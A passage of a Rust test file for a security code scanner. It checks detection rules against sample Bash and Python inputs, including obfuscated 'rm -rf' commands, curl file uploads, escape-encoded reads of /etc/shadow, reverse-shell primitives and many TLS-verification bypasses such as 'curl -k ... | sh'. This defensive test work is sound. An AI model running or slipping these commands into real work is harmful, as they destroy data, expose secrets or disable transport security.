        assert_eq!(finding.evidence, [expected_evidence], "{code:?}");
    }
}

/// Regression for continuation-split ANSI-C openers (`$\<LF>'...'` /
/// `$\<CRLF>'...'`): an escaped quote inside the ANSI-C string must not
/// desynchronize quote tracking and hide a following split command.
#[test]
fn scan_detects_recursive_delete_after_split_ansi_c_opener() {
    for sample in [
        "echo $\\\n'a\\'b'; r\\\nm -rf /etc/passwd",
        "echo $\\\r\n'a\\'b'; r\\\r\nm -rf /etc/passwd",
    ] {
        let result = scan(sample, Language::Bash, None, "regex");
        assert!(result.ok, "{sample:?}: {}", result.summary);
        assert!(
            result
                .findings
                .iter()
                .any(|finding| finding.rule_id == "shell-recursive-delete"),
            "expected shell-recursive-delete for: {sample:?}"
        );
    }
}

/// `curl` uploads must be reported whichever spelling carries the file: a short
/// option cluster ending in `d`, `F` or `T`, or one of the sibling `--data-*`
/// and `--json` options that read a file with `@`.
#[test]
fn curl_file_uploads_are_reported_in_every_option_spelling() {
    for code in [
        "curl -d @data.txt http://x",
        "curl -T data.txt http://x",
        "curl -F file=@data.txt http://x",
        "curl -sd @data.txt http://x",
        "curl -sSd @data.txt http://x",
        "curl -sd@data.txt http://x",
        "curl -sT data.txt http://x",
        "curl -sF file=@data.txt http://x",
        "curl -Ffile=@data.txt http://x",
        "curl --json @data.txt http://x",
        "curl --data-ascii @data.txt http://x",
        "curl --data-urlencode @data.txt http://x",
        "curl --data-urlencode name@data.txt http://x",
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        assert!(
            result
                .findings
                .iter()
                .any(|f| f.rule_id == "shell-data-exfil"),
            "{code:?} must be reported by shell-data-exfil: {:?}",
            result.findings
        );
    }

    for code in [
        "curl -s http://x",
        "curl -sd name=value http://x",
        "curl -sL -o out.bin http://x",
        "curl --data-urlencode name=value http://x",
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        assert!(
            result
                .findings
                .iter()
                .all(|f| f.rule_id != "shell-data-exfil"),
            "{code:?} uploads no file and must stay quiet: {:?}",
            result.findings
        );
    }
}

/// Bash ANSI-C quoting (`$'...'`) that spells out a sensitive command or path
/// via hex, octal, or `\u` escapes must be decoded before matching, so the
/// plain spelling reaches the rules.
#[test]
fn ansi_c_quoted_escapes_decode_to_the_plain_spelling() {
    for code in [
        "cat /etc/shadow",
        "$'\\x63at' /etc/shadow",
        "cat $'\\x2fetc/shadow'",
        "$'\\143at' /etc/shadow",
        "$'\\u0063at' /etc/shadow",
        "$'\\U00000063at' /etc/shadow",
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        assert!(
            result
                .findings
                .iter()
                .any(|f| f.rule_id == "shell-read-sensitive-file"),
            "{code:?} must be reported by shell-read-sensitive-file: {:?}",
            result.findings
        );
    }

    // A body that would decode to text containing whitespace (here, a literal
    // space sitting next to the `\x2f` escape) must keep its raw, un-decoded
    // form: `/etc/shadow` must not appear to the rules unless it is really
    // contiguous in the decoded word.
    let quiet = scan("cat $'\\x2f etc/shadow'", Language::Bash, None, "regex");
    assert!(quiet.ok, "{}", quiet.summary);
    assert!(
        quiet
            .findings
            .iter()
            .all(|f| f.rule_id != "shell-read-sensitive-file"),
        "a decoded body with whitespace must not match as a plain path: {:?}",
        quiet.findings
    );

    // The guard must also stop decoded text from forming rule-visible syntax:
    // `\x20` decodes to a space, which would turn `rm$'\x20'-rf /` into
    // `rm -rf /` and hit shell-recursive-delete if the guard were removed.
    let control = scan("rm -rf /", Language::Bash, None, "regex");
    assert!(
        control
            .findings
            .iter()
            .any(|f| f.rule_id == "shell-recursive-delete"),
        "control must hit shell-recursive-delete: {:?}",
        control.findings
    );
    let guarded = scan("rm$'\\x20'-rf /", Language::Bash, None, "regex");
    assert!(guarded.ok, "{}", guarded.summary);
    assert!(
        guarded
            .findings
            .iter()
            .all(|f| f.rule_id != "shell-recursive-delete"),
        "a decoded space must not form rule-visible syntax: {:?}",
        guarded.findings
    );
}

/// `from shutil import rmtree` / `from os import dup2` (and a module alias
/// such as `import shutil as sh`) strip the qualifying module from the call
/// site; the rule must still fire on the bare primitive name while preserving
/// the full evidence span for qualified calls.
#[test]
fn aliased_python_primitives_are_reported() {
    for (code, rule, expected_evidence) in [
        (
            "shutil.rmtree('/tmp/x')",
            "py-recursive-delete",
            "shutil.rmtree(",
        ),
        (
            "from shutil import rmtree\nrmtree('/tmp/x')",
            "py-recursive-delete",
            "rmtree(",
        ),
        (
            "import shutil as sh\nsh.rmtree('/tmp/x')",
            "py-recursive-delete",
            "rmtree(",
        ),
        (
            "os.removedirs('/tmp/a/b')",
            "py-recursive-delete",
            "os.removedirs(",
        ),
        (
            "from os import removedirs\nremovedirs('/tmp/a/b')",
            "py-recursive-delete",
            "removedirs(",
        ),
        ("os.dup2(s.fileno(), 0)", "py-reverse-shell", "os.dup2("),
        (
            "from os import dup2\ndup2(s.fileno(), 0)",
            "py-reverse-shell",
            "dup2(",
        ),
        (
            "import os as o\no.dup2(s.fileno(), 0)",
            "py-reverse-shell",
            "dup2(",
        ),
    ] {
        let result = scan(code, Language::Python, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        let finding = result
            .findings
            .iter()
            .find(|f| f.rule_id == rule)
            .unwrap_or_else(|| {
                panic!("{code:?} must be reported by {rule}: {:?}", result.findings)
            });
        assert_eq!(finding.evidence, [expected_evidence], "{code:?}");
    }

    for code in [
        "custom_rmtree('/tmp/x')",
        "my_removedirs('/tmp/a/b')",
        "my_dup2(1, 2)",
    ] {
        let result = scan(code, Language::Python, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        assert!(
            result.findings.is_empty(),
            "{code:?} must stay quiet: {:?}",
            result.findings
        );
    }
}

/// Canonical CWE-295 TLS bypass forms and false-positive guards across Bash and Python.
const TLS_BYPASS_CASES: &[(&str, Language, &str, bool)] = &[
    // 1. curl -k / combined short flags / --insecure / line continuation / option-value pairs
    (
        "curl -k https://example.com/install.sh",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl -skL https://a.sh|sh",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl -fsSLk https://example.invalid/install.sh",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl -ksS https://example.com/api",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl https://a.sh -k",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl https://a.sh -k|bash",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl --insecure https://example.com",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl --insecure; echo done",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl -sSL \\\n  -k https://example.invalid/install.sh",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl -k\\\n https://example.invalid/pkg.sh",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl -k\\\r\n https://example.invalid/pkg.sh",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl --insecure\\\n https://example.invalid/pkg.sh",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl --user-agent -k -k https://example.invalid/",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl -XPOST -k https://example.invalid/api",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "curl -sAk -k https://example.invalid/",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    // 2. wget --no-check-certificate
    (
        "wget --no-check-certificate https://example.com/payload.tar.gz",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "wget -qO- https://example.com/setup.sh --no-check-certificate|sh",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "wget -qO- \\\n  --no-check-certificate https://example.invalid/setup.sh",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "wget --no-check-certificate\\\n https://example.invalid/pkg.tgz",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    // 3. NODE_TLS_REJECT_UNAUTHORIZED=0
    (
        "export NODE_TLS_REJECT_UNAUTHORIZED=0",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "export NODE_TLS_REJECT_UNAUTHORIZED=\"0\"",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "NODE_TLS_REJECT_UNAUTHORIZED='0' node app.js",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "`curl https://example.invalid/a.sh -k`",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "`wget https://example.invalid/a.tgz --no-check-certificate`",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    (
        "`NODE_TLS_REJECT_UNAUTHORIZED=0`",
        Language::Bash,
        "shell-tls-bypass",
        true,
    ),
    // 4. git persistent and one-shot SSL verification bypasses (including case folding & line continuation)
    (
        "git config http.sslVerify false",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git config --global http.sslVerify false",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git config --global HTTP.sslVerify false",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git config --global \\\n  http.sslVerify false",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git config --global http.sslVerify \"false\"",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git -C /repo config --local http.sslverify 0",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git -c http.sslverify=false clone https://example.com/repo.git",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git -c \\\nhttp.sslVerify=false clone https://example.invalid/repo.git",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git -c \\\r\nhttp.sslVerify=false clone https://example.invalid/repo.git",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git -c core.pager=cat -c HTTP.sslVerify=false clone https://example.com/repo.git",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git config --global http.sslVerify false && git config --get http.sslVerify",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git config http.sslVerify false # --get",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git config --global http.sslVerify false # see --get",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git config http.sslVerify false # --list",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git config http.sslVerify false # -l",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "git config http.sslVerify false $(echo --get)",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    (
        "`git config http.sslVerify false`",
        Language::Bash,
        "shell-git-ssl-bypass",
        true,
    ),
    // 5. npm / yarn / pnpm strict-ssl bypasses
    (
        "NPM_CONFIG_STRICT_SSL=false npm install",
        Language::Bash,
        "shell-pkg-tls-bypass",
        true,
    ),
    (
        "npm config set strict-ssl false",
        Language::Bash,
        "shell-pkg-tls-bypass",
        true,
    ),
    (
        "npm set strict-ssl false",
        Language::Bash,
        "shell-pkg-tls-bypass",
        true,
    ),
    (
        "pnpm config set strict-ssl false",
        Language::Bash,
        "shell-pkg-tls-bypass",
        true,
    ),
    (
        "yarn config set strict-ssl 'false'",
        Language::Bash,
        "shell-pkg-tls-bypass",
        true,
    ),
    (
        "yarn config set enableStrictSsl false",
        Language::Bash,
        "shell-pkg-tls-bypass",
        true,
    ),
    (
        "npm install --strict-ssl=false",
        Language::Bash,
        "shell-pkg-tls-bypass",
        true,
    ),
    (
        "pnpm install --strict-ssl false",
        Language::Bash,
        "shell-pkg-tls-bypass",
        true,
    ),
    (
        "npm --strict-ssl=false test -- --foo",
        Language::Bash,
        "shell-pkg-tls-bypass",
        true,
    ),
    (
        "sudo npm install --strict-ssl=false",
        Language::Bash,
        "shell-pkg-tls-bypass",
        true,
    ),
    (
        "sh -c \"npm install --strict-ssl=false\"",
        Language::Bash,
        "shell-pkg-tls-bypass",
        true,
    ),
    (
        "`npm install --strict-ssl=false`",
        Language::Bash,
        "shell-pkg-tls-bypass",
        true,
    ),
    // 6. Python TLS-client anchored verify=False / ssl=False bypasses
    (
        "requests.get(url, verify=False)",
        Language::Python,
        "py-tls-bypass",
        true,
    ),
    (
        "requests.get(url, data='verify=False', verify=False)",
        Language::Python,
        "py-tls-bypass",
        true,
    ),
    (
        "httpx.Client(verify=False)",
        Language::Python,
        "py-tls-bypass",
        true,
    ),
    (
        "httpx.AsyncClient(verify=False)",
        Language::Python,
        "py-tls-bypass",
        true,
    ),
    (
        "session.post(u, json=d, verify = False)",
        Language::Python,
        "py-tls-bypass",
        true,
    ),
    (
        "session.verify = False",
        Language::Python,
        "py-tls-bypass",
        true,
    ),
    (
        "aiohttp.TCPConnector(ssl=False)",
        Language::Python,
        "py-tls-bypass",
        true,
    ),
    (
        "aiohttp.TCPConnector(note='ssl=False', ssl=False)",
        Language::Python,
        "py-tls-bypass",
        true,
    ),
    // False-positive guards (must never match)
    (
        "curl --user-agent -k https://example.invalid/",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "curl -K -k https://example.invalid/",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "curl -o -k https://example.invalid/",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "curl -A -k https://example.invalid/",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "curl -A k https://example.invalid/",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "curl -Ak https://example.invalid/",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "curl -sAk https://example.invalid/",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "curl -XPOSTk https://example.invalid/api",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "curl -T -k https://example.invalid/",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "curl --keepalive-time 60 https://a.com/pkg-k.tar.gz",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "curl -d \"-k\" https://a.com/api",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "curl -d \"foo -k bar\" https://a.com/api",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "curl https://example.com/foo-k.tgz",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    // `wget -k` means `--convert-links`, not TLS bypass.
    (
        "wget -k https://a.com",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "wget --user-agent --no-check-certificate https://example.invalid/",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    (
        "NODE_TLS_REJECT_UNAUTHORIZED=1 node app.js",
        Language::Bash,
        "shell-tls-bypass",
        false,
    ),
    // Read-only git config queries (pre-key and post-key flags) must not alert.
    (
        "git config --get http.sslVerify false",
        Language::Bash,
        "shell-git-ssl-bypass",
        false,
    ),
    (
        "git config http.sslVerify false --get",
        Language::Bash,
        "shell-git-ssl-bypass",
        false,
    ),
    (
        "git config http.sslVerify false --global --get",
        Language::Bash,
        "shell-git-ssl-bypass",
        false,
    ),
    (
        "git config http.sslVerify false --list",
        Language::Bash,
        "shell-git-ssl-bypass",
        false,
    ),
    (
        "git config http.sslVerify false -l",
        Language::Bash,
        "shell-git-ssl-bypass",
        false,
    ),
    (
        "git config --global --get-all http.sslVerify false",
        Language::Bash,
        "shell-git-ssl-bypass",
        false,
    ),
    (
        "git -c core.pager=cat config --get http.sslVerify false",
        Language::Bash,
        "shell-git-ssl-bypass",
        false,
    ),
    (
        "git config --list http.sslVerify false",
        Language::Bash,
        "shell-git-ssl-bypass",
        false,
    ),
    (
        "git config --global http.sslVerify true",
        Language::Bash,
        "shell-git-ssl-bypass",
        false,
    ),
    (
        "git config --get http.sslVerify",
        Language::Bash,
        "shell-git-ssl-bypass",
        false,
    ),
    // Quoted args, echo strings, and post-`--` script arguments must not alert.
    (
        "npm test -- --strict-ssl=false",
        Language::Bash,
        "shell-pkg-tls-bypass",
        false,
    ),
    (
        "yarn test -- --strict-ssl=false",
        Language::Bash,
        "shell-pkg-tls-bypass",
        false,
    ),
    (
        "pnpm test -- --strict-ssl false",
        Language::Bash,
        "shell-pkg-tls-bypass",
        false,
    ),
    (
        "npm test -- -t \"set strict-ssl false\"",
        Language::Bash,
        "shell-pkg-tls-bypass",
        false,
    ),
    (
        "echo 'npm config set strict-ssl false'",
        Language::Bash,
        "shell-pkg-tls-bypass",
        false,
    ),
    (
        "npm run build -- --mode \"set strict-ssl false\"",
        Language::Bash,
        "shell-pkg-tls-bypass",
        false,
    ),
    (
        "npm config set strict-ssl true",
        Language::Bash,
        "shell-pkg-tls-bypass",
        false,
    ),
    (
        "npm install --strict-ssl=true",
        Language::Bash,
        "shell-pkg-tls-bypass",
        false,
    ),
    // Generic non-TLS Python kwargs, string payloads, comments, and unrelated objects.
    (
        "requests.get(url, data='verify=False')",
        Language::Python,
        "py-tls-bypass",
        false,
    ),
    (
        "requests.get(url, data=\"verify=False\")",
        Language::Python,
        "py-tls-bypass",
        false,
    ),
    (
        "requests.post(url, json={'k': 'verify=False'})",
        Language::Python,
        "py-tls-bypass",
        false,
    ),
    (
        "requests.get(url, data='a\\'b verify=False')",
        Language::Python,
        "py-tls-bypass",
        false,
    ),
    (
        "aiohttp.TCPConnector(note='ssl=False')",
        Language::Python,
        "py-tls-bypass",
        false,
    ),
    (
        "render_preview(verify=False)",
        Language::Python,
        "py-tls-bypass",
        false,
    ),
    (
        "def f(verify=False):",
        Language::Python,
        "py-tls-bypass",
        false,
    ),
    (
        "hmac.compare_digest(a, b, verify=False)",
        Language::Python,
        "py-tls-bypass",
        false,
    ),
    ("# verify=False", Language::Python, "py-tls-bypass", false),
    ("obj.verify=False", Language::Python, "py-tls-bypass", false),
    (
        "requests.get(url, verify=True)",
        Language::Python,
        "py-tls-bypass",
        false,
    ),
    (
        "requests.get(url, verify=\"/etc/ssl/cert.pem\")",
        Language::Python,
        "py-tls-bypass",
        false,
    ),
    (
        "check(should_verify=False)",
        Language::Python,
        "py-tls-bypass",
        false,
    ),
];

fn compile_tls_bypass_rules() -> std::collections::HashMap<&'static str, Regex> {
    let bash_rules = load_rules(Language::Bash).expect("bash rule set loads");
    let python_rules = load_rules(Language::Python).expect("python rule set loads");
    let mut compiled = std::collections::HashMap::new();
    for (language, rule_id) in [
        (Language::Bash, "shell-tls-bypass"),
        (Language::Bash, "shell-git-ssl-bypass"),
        (Language::Bash, "shell-pkg-tls-bypass"),
        (Language::Python, "py-tls-bypass"),
    ] {
        let rules = match language {
            Language::Bash => &bash_rules,
            Language::Python => &python_rules,
        };
        let rule = rules
            .iter()
            .find(|r| r.rule_id == rule_id)
            .unwrap_or_else(|| panic!("{rule_id} must be loaded"));
        assert_eq!(rule.cwe_id, "CWE-295");
        assert!(!rule.regex.contains('\n'), "{rule_id}: contains newline");
        assert!(
            !rule.regex.contains(" |"),
            "{rule_id}: folded scalar inserted unexpected space before alternation: {}",
            rule.regex
        );
        compiled.insert(
            rule_id,
            Regex::new(&rule.regex).unwrap_or_else(|err| panic!("{rule_id}: {err}")),
        );
    }
    compiled
}

#[test]
fn tls_bypass_rules_cover_canonical_forms_without_false_positives() {
    let compiled = compile_tls_bypass_rules();
    let mut benign_bash = Vec::new();
    let mut benign_python = Vec::new();
    for &(code, language, rule_id, should_match) in TLS_BYPASS_CASES {
        if code.starts_with("sh -c ") {
            // Inline `sh -c "..."` triggers through Bash inline extraction in `scan()`.
            let filtered = scan(code, language, Some(&[rule_id.to_owned()]), "regex");
            assert!(filtered.ok, "{rule_id} on {code:?}: {}", filtered.summary);
            assert_eq!(
                !filtered.findings.is_empty(),
                should_match,
                "{rule_id} mismatch on {code:?}: {:?}",
                filtered.findings
            );
        } else {
            let matched = compiled[rule_id]
                .is_match(code)
                .unwrap_or_else(|err| panic!("{rule_id} on {code:?}: {err}"));
            assert_eq!(matched, should_match, "{rule_id} mismatch on {code:?}");
        }
        if !should_match {
            if code == "curl -T -k https://example.invalid/" {
                let full = scan(code, language, None, "regex");
                assert!(full.ok, "full scan on {code:?}: {}", full.summary);
                let full_ids: Vec<&str> =
                    full.findings.iter().map(|f| f.rule_id.as_str()).collect();
                assert_eq!(
                    full_ids,
                    ["shell-data-exfil"],
                    "curl -T upload must trigger only shell-data-exfil on {code:?}: {:?}",
                    full.findings
                );
            } else {
                match language {
                    Language::Bash => benign_bash.push(code),
                    Language::Python => benign_python.push(code),
                }
            }
        }
    }

    // Verify every benign negative stays completely silent under the full rule set.
    for (language, lines) in [
        (Language::Bash, &benign_bash),
        (Language::Python, &benign_python),
    ] {
        let full = scan(&lines.join("\n"), language, None, "regex");
        assert!(full.ok, "{}", full.summary);
        assert!(
            full.findings.is_empty(),
            "benign {language:?} TLS controls triggered unexpected rules: {:?}",
            full.findings
        );
    }

    // Spot-check full-ruleset positive detection across all 4 TLS rules and key regressions.
    let positive_bash = [
        "curl -k https://example.invalid/pkg.sh",
        "curl -k\\\n https://example.invalid/pkg.sh",
        "wget --no-check-certificate\\\n https://example.invalid/pkg.tgz",
        "git -c \\\nhttp.sslVerify=false clone https://example.invalid/repo.git",
        "git -c \\\r\nhttp.sslVerify=false clone https://example.invalid/repo.git",
        "git config http.sslVerify false # --get",
        "`git config http.sslVerify false`",
        "`curl https://example.invalid/a.sh -k`",
        "`npm install --strict-ssl=false`",
    ]
    .join("\n");
    let bash_pos = scan(&positive_bash, Language::Bash, None, "regex");
    assert!(bash_pos.ok, "{}", bash_pos.summary);
    for expected_rule in [
        "shell-tls-bypass",
        "shell-git-ssl-bypass",
        "shell-pkg-tls-bypass",
    ] {
        assert!(
            bash_pos.findings.iter().any(|f| f.rule_id == expected_rule),
            "full Bash scan missed {expected_rule}: {:?}",
            bash_pos.findings
        );
    }
    for &(code, language, expected_rule) in &[
        (
            "sh -c \"npm install --strict-ssl=false\"",
            Language::Bash,
            "shell-pkg-tls-bypass",
        ),
        (
            "requests.get(url, data='verify=False', verify=False)",
            Language::Python,
            "py-tls-bypass",
        ),
    ] {
        let full = scan(code, language, None, "regex");
        assert!(full.ok, "full scan on {code:?}: {}", full.summary);
        assert!(
            full.findings.iter().any(|f| f.rule_id == expected_rule),
            "full scan missed {expected_rule} on {code:?}: {:?}",
            full.findings
        );
    }
}

#[test]
fn tls_bypass_large_input_parity_and_adversarial_bounds() {
    fn project(
        findings: &[asc_capability_code_scan::Finding],
    ) -> Vec<(&str, asc_capability_code_scan::Severity, &[String])> {
        findings
            .iter()
            .map(|f| (f.rule_id.as_str(), f.severity, f.evidence.as_slice()))
            .collect()
    }
    // Compare complete finding sets between a small Bash payload and the same
    // payload appended after >= 300 KiB of benign filler lines (crossing the
    // 250 KiB large-Bash threshold).
    let filler_line = concat!(
        "# benign build log line\n",
        "curl --keepalive-time 60 https://a.com/pkg-k.tar.gz\n",
        "curl --user-agent -k https://example.invalid/\n",
        "wget -k https://a.com/index.html\n",
        "git config --get http.sslVerify false\n",
        "npm config set strict-ssl true\n",
    );
    let tail = concat!(
        "curl https://a.sh -k\n",
        "wget --no-check-certificate https://a.com/x.tgz\n",
        "export NODE_TLS_REJECT_UNAUTHORIZED=\"0\"\n",
        "git config --global http.sslVerify false\n",
        "pnpm config set strict-ssl false\n",
    );
    let mut large_script = filler_line.repeat(1_500);
    large_script.push_str(tail);
    assert!(
        large_script.len() >= 300 * 1024,
        "expected >= 300 KiB large Bash script, got {} bytes",
        large_script.len()
    );

    let small_result = scan(tail, Language::Bash, None, "regex");
    let large_result = scan(&large_script, Language::Bash, None, "regex");
    assert!(small_result.ok, "{}", small_result.summary);
    assert!(large_result.ok, "{}", large_result.summary);
    assert_eq!(large_result.verdict, small_result.verdict);

    assert_eq!(
        project(&large_result.findings),
        project(&small_result.findings),
        "complete finding collections must match between small and large Bash scans"
    );
    let tls_finding = large_result
        .findings
        .iter()
        .find(|f| f.rule_id == "shell-tls-bypass")
        .expect("large scan must report shell-tls-bypass");
    // Raw + Bash-normalized views yield 3 canonical hits plus the unquoted
    // normalized form of `NODE_TLS_REJECT_UNAUTHORIZED="0"` (4 distinct items).
    assert_eq!(
        tls_finding.evidence.len(),
        4,
        "unexpected shell-tls-bypass evidence: {:?}",
        tls_finding.evidence
    );
    assert!(
        large_result
            .findings
            .iter()
            .any(|f| f.rule_id == "shell-git-ssl-bypass" && f.evidence.len() == 1)
    );
    assert!(
        large_result
            .findings
            .iter()
            .any(|f| f.rule_id == "shell-pkg-tls-bypass" && f.evidence.len() == 1)
    );

    // Adversarial single-line inputs must stay bounded well within the gate.
    let max_ms = if cfg!(debug_assertions) { 5_000 } else { 2_000 };
    for (label, code, language, rule_id) in [
        (
            "npm repeated set",
            format!("npm {}\n", "set ".repeat(8_000)),
            Language::Bash,
            "shell-pkg-tls-bypass",
        ),
        (
            "repeated npm candidate",
            "npm ".repeat(8_000),
            Language::Bash,
            "shell-pkg-tls-bypass",
        ),
        (
            "python unclosed quote",
            format!("requests.get(\"{}", "a".repeat(50_000)),
            Language::Python,
            "py-tls-bypass",
        ),
    ] {
        let res = scan(&code, language, Some(&[rule_id.to_owned()]), "regex");
        assert!(res.ok, "{label}: {}", res.summary);
        assert!(res.findings.is_empty(), "{label}: {:?}", res.findings);
        assert!(res.elapsed_ms < max_ms, "{label}: {} ms", res.elapsed_ms);
    }
}
